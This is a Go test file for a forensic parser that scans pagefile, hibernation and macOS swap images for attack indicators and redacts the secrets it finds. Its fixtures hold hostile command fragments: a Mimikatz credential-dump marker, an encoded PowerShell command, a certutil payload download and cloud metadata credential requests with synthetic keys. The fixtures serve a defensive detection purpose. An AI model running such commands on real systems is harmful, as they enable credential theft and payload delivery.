package pagefile

import (
	"bytes"
	"context"
	"encoding/binary"
	"errors"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"tracefall/internal/model"
	"tracefall/internal/parsers"
)

func TestDetect(t *testing.T) {
	p := New()
	wantMatch := []string{
		"C/pagefile.sys",
		"PAGEFILE.SYS",
		`C:\swapfile.sys`,
		"hiberfil.sys",
		"private/var/vm/sleepimage",
		"sleepimage",
		"private/var/vm/swapfile0",
		"private/var/vm/swapfile15",
	}
	for _, rel := range wantMatch {
		if !p.Detect(rel) {
			t.Errorf("Detect(%q) = false, want true", rel)
		}
	}

	wantReject := []string{
		"pagefile.txt",
		"swapfile.txt",
		"swapfile_old",
		"swapfile0.bak",
		"swapfile",
		"hiberfil.sys.bak",
		"memory.raw",
		"lsass.dmp",
	}
	for _, rel := range wantReject {
		if p.Detect(rel) {
			t.Errorf("Detect(%q) = true, want false", rel)
		}
	}
}

func TestParse_PagefileIndicatorsAndRedaction(t *testing.T) {
	// Build a synthetic pagefile with zero pages interspersed with non-zero pages.
	var buf bytes.Buffer
	// 4 zero pages (16 KiB)
	buf.Write(make([]byte, 4*pageSize))

	// Page 4: YARA-lite markers (Mimikatz) + PowerShell command with Bearer token
	p4 := make([]byte, pageSize)
	copy(p4[64:], []byte("sekurlsa::logonpasswords ... gentilkiwi synthetic marker"))
	copy(p4[512:], []byte(`powershell.exe -enc SQBFAFgA -Headers "Authorization: Bearer SYNTH_BEARER_SECRET_TOKEN_98765" https://example.com/a`))
	buf.Write(p4)

	// 2 zero pages
	buf.Write(make([]byte, 2*pageSize))

	// Page 7: sqlcmd with password + Cloud IMDS with JSON secret & JWT
	p7 := make([]byte, pageSize)
	copy(p7[32:], []byte(`sqlcmd -S 198.51.100.10 -U sa -P SyntheticDbPass42! -Q "SELECT 1"`))
	copy(p7[512:], []byte(`GET http://169.254.169.254/latest/meta-data/iam/security-credentials/demo-role {"AccessKeyId":"AKIAIOSFODNN7EXAMPLE","SecretAccessKey":"SYNTH_AWS_SECRET_XYZ987","Token":"eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJkZW1vIn0.synthsig123456"}`))
	buf.Write(p7)

	// Page 8: UTF-16LE certutil command fragment
	p8 := make([]byte, pageSize)
	wideCmd := asciiToUTF16LE([]byte(`certutil.exe -urlcache -f https://example.org/payload.bin`))
	copy(p8[128:], wideCmd)
	buf.Write(p8)

	path := filepath.Join(t.TempDir(), "pagefile.sys")
	if err := os.WriteFile(path, buf.Bytes(), 0o600); err != nil {
		t.Fatal(err)
	}

	res, err := New().ParseWithContext(path, parsers.ParseContext{EvidencePath: "C/pagefile.sys"})
	if err != nil {
		t.Fatalf("ParseWithContext error: %v", err)
	}
	if len(res.Events) != len(res.Raw) {
		t.Fatalf("event/raw count mismatch: %d vs %d", len(res.Events), len(res.Raw))
	}

	kinds := map[string]bool{}
	rules := map[string]bool{}
	forbiddenSecrets := []string{
		"SYNTH_BEARER_SECRET_TOKEN_98765",
		"SyntheticDbPass42!",
		"SYNTH_AWS_SECRET_XYZ987",
		"AKIAIOSFODNN7EXAMPLE",
		"eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJkZW1vIn0.synthsig123456",
	}

	for i, ev := range res.Events {
		if ev.EventType != model.EventPagefileIndicator {
			t.Errorf("event[%d] type = %q, want %q", i, ev.EventType, model.EventPagefileIndicator)
		}
		if !ev.Timestamp.IsZero() {
			t.Errorf("event[%d] timestamp = %v, want zero (undated)", i, ev.Timestamp)
		}
		if ev.Extra["source_kind"] != "pagefile" {
			t.Errorf("event[%d] source_kind = %q, want pagefile", i, ev.Extra["source_kind"])
		}
		if ev.Extra["claim_scope"] != "pagefile_byte_presence" || ev.Extra["claim_note"] == "" {
			t.Errorf("event[%d] missing claim metadata: %+v", i, ev.Extra)
		}
		kinds[ev.Extra["indicator_kind"]] = true
		rules[ev.Extra["rule_name"]] = true

		// Assert ZERO raw credential/token leakage in Event.Extra and RawEvidence.
		for k, v := range ev.Extra {
			for _, secret := range forbiddenSecrets {
				if strings.Contains(v, secret) {
					t.Errorf("SECRET LEAK in event[%d].Extra[%q]: %q", i, k, v)
				}
			}
		}
		for _, secret := range forbiddenSecrets {
			if strings.Contains(res.Raw[i].Raw, secret) {
				t.Errorf("SECRET LEAK in raw[%d]: %q", i, res.Raw[i].Raw)
			}
		}
	}

	for _, wantKind := range []string{"yara_lite", "command_fragment", "cloud_imds"} {
		if !kinds[wantKind] {
			t.Errorf("missing indicator_kind %q (got kinds=%v, rules=%v)", wantKind, kinds, rules)
		}
	}
	for _, wantRule := range []string{"mimikatz_sekurlsa_markers", "powershell_encoded_or_iex", "sqlcmd_execution", "certutil_download_or_decode", "cloud_imds_aws"} {
		if !rules[wantRule] {
			t.Errorf("missing expected rule %q (got rules=%v)", wantRule, rules)
		}
	}

	// Verify coverage notes recorded skipped zero pages.
	notesJoined := strings.Join(res.Coverage.Notes, "; ")
	if !strings.Contains(notesJoined, "all-zero 4 KiB pages") {
		t.Errorf("expected skipped zero-page note, got %v", res.Coverage.Notes)
	}
}

func TestParse_MacOSSleepimageEncryptedDMGAndHiberfilHeader(t *testing.T) {
	// 1. macOS sleepimage with encrcdsa DMG header
	macDir := t.TempDir()
	sleepPath := filepath.Join(macDir, "sleepimage")
	page := make([]byte, pageSize)
	copy(page[123:], []byte("encrcdsa\x00\x00\x00\x02synthetic-dmg-header"))
	if err := os.WriteFile(sleepPath, page, 0o600); err != nil {
		t.Fatal(err)
	}

	res, err := New().ParseWithContext(sleepPath, parsers.ParseContext{EvidencePath: "private/var/vm/sleepimage"})
	if err != nil {
		t.Fatalf("sleepimage Parse error: %v", err)
	}
	if len(res.Events) != 1 {
		t.Fatalf("sleepimage events = %d, want 1: %+v", len(res.Events), res.Events)
	}
	ev := res.Events[0]
	if ev.Extra["source_kind"] != "macos_sleepimage" ||
		ev.Extra["indicator_kind"] != "encrypted_dmg_header" ||
		ev.Extra["rule_name"] != "macos_encrypted_dmg_header" ||
		ev.Extra["indicator"] != "encrcdsa" {
		t.Errorf("unexpected sleepimage event extras: %+v", ev.Extra)
	}

	// 2. Windows hiberfil.sys header detection
	hiberPath := filepath.Join(t.TempDir(), "hiberfil.sys")
	hiberBuf := make([]byte, pageSize)
	copy(hiberBuf[0:4], []byte("HIBR"))
	binary.LittleEndian.PutUint32(hiberBuf[4:8], 2)
	if err := os.WriteFile(hiberPath, hiberBuf, 0o600); err != nil {
		t.Fatal(err)
	}
	hres, err := New().ParseWithContext(hiberPath, parsers.ParseContext{EvidencePath: "C/hiberfil.sys"})
	if err != nil {
		t.Fatalf("hiberfil Parse error: %v", err)
	}
	joinedNotes := strings.Join(hres.Coverage.Notes, " | ")
	if !strings.Contains(joinedNotes, "hiberfil.sys") || !strings.Contains(joinedNotes, "signature=HIBR") {
		t.Errorf("expected hiberfil header note, got %v", hres.Coverage.Notes)
	}
}

func TestParseStream_InvariantsOverlapAndErrors(t *testing.T) {
	// Use a small 8 KiB chunk size to verify 4 KiB overlap catches an indicator
	// straddling the 8 KiB chunk boundary, and verify all isolate_stream.go invariants.
	p := &Parser{
		maxScanBytes: 64 << 20,
		maxEvents:    2000,
		chunkSize:    8192,
	}

	raw := make([]byte, 16384)
	// Fill non-zero padding so neither chunk is all-zero.
	for i := range raw {
		raw[i] = '.'
	}
	// Place Cloud IMDS URL straddling byte offset 8192.
	imds := []byte("http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01")
	copy(raw[8192-20:], imds)
	// Duplicate the same IMDS URL later to exercise dedup -> Unmapped accounting.
	copy(raw[12000:], imds)

	path := filepath.Join(t.TempDir(), "swapfile0")
	if err := os.WriteFile(path, raw, 0o600); err != nil {
		t.Fatal(err)
	}

	received := 0
	undated := 0
	var gotEvents []model.Event
	cov, err := p.ParseStream(context.Background(), path, parsers.ParseContext{EvidencePath: "private/var/vm/swapfile0"}, func(batch parsers.ParseResult) error {
		if len(batch.Events) != len(batch.Raw) {
			t.Errorf("batch event/raw mismatch: %d vs %d", len(batch.Events), len(batch.Raw))
		}
		for i, ev := range batch.Events {
			if ev.SourceReference == "" || ev.SourceReference != batch.Raw[i].SourceReference {
				t.Errorf("source ref mismatch: %q vs %q", ev.SourceReference, batch.Raw[i].SourceReference)
			}
			if ev.Timestamp.IsZero() {
				undated++
			}
		}
		received += len(batch.Events)
		gotEvents = append(gotEvents, batch.Events...)
		return nil
	})
	if err != nil {
		t.Fatalf("ParseStream error: %v", err)
	}

	// Check every isolate_stream.go invariant explicitly.
	emitted := cov.Mapped
	if cov.EmittedEvents != nil {
		emitted = *cov.EmittedEvents
	}
	if emitted != received {
		t.Errorf("emitted (%d) != received (%d)", emitted, received)
	}
	if emitted < cov.Mapped {
		t.Errorf("emitted (%d) < cov.Mapped (%d)", emitted, cov.Mapped)
	}
	if cov.Mapped+cov.Unmapped != cov.RecordsRead {
		t.Errorf("Mapped(%d)+Unmapped(%d) != RecordsRead(%d)", cov.Mapped, cov.Unmapped, cov.RecordsRead)
	}
	if cov.Undated != undated {
		t.Errorf("cov.Undated(%d) != undated(%d)", cov.Undated, undated)
	}
	if cov.LimitReached {
		t.Error("cov.LimitReached should be false")
	}
	if received != 1 {
		t.Fatalf("received = %d, want 1 deduplicated boundary-straddling IMDS event: %+v", received, gotEvents)
	}
	if gotEvents[0].Extra["source_kind"] != "macos_swapfile" || gotEvents[0].Extra["rule_name"] != "cloud_imds_azure" {
		t.Errorf("unexpected event extras: %+v", gotEvents[0].Extra)
	}

	// Verify sink error propagation.
	sentinel := errors.New("stop stream")
	_, err = p.ParseStream(context.Background(), path, parsers.ParseContext{}, func(parsers.ParseResult) error {
		return sentinel
	})
	if !errors.Is(err, sentinel) {
		t.Errorf("sink error = %v, want %v", err, sentinel)
	}

	// Verify context cancellation.
	cctx, cancel := context.WithCancel(context.Background())
	cancel()
	_, err = p.ParseStream(cctx, path, parsers.ParseContext{}, func(parsers.ParseResult) error {
		return nil
	})
	if !errors.Is(err, context.Canceled) {
		t.Errorf("cancelled error = %v, want context.Canceled", err)
	}
}
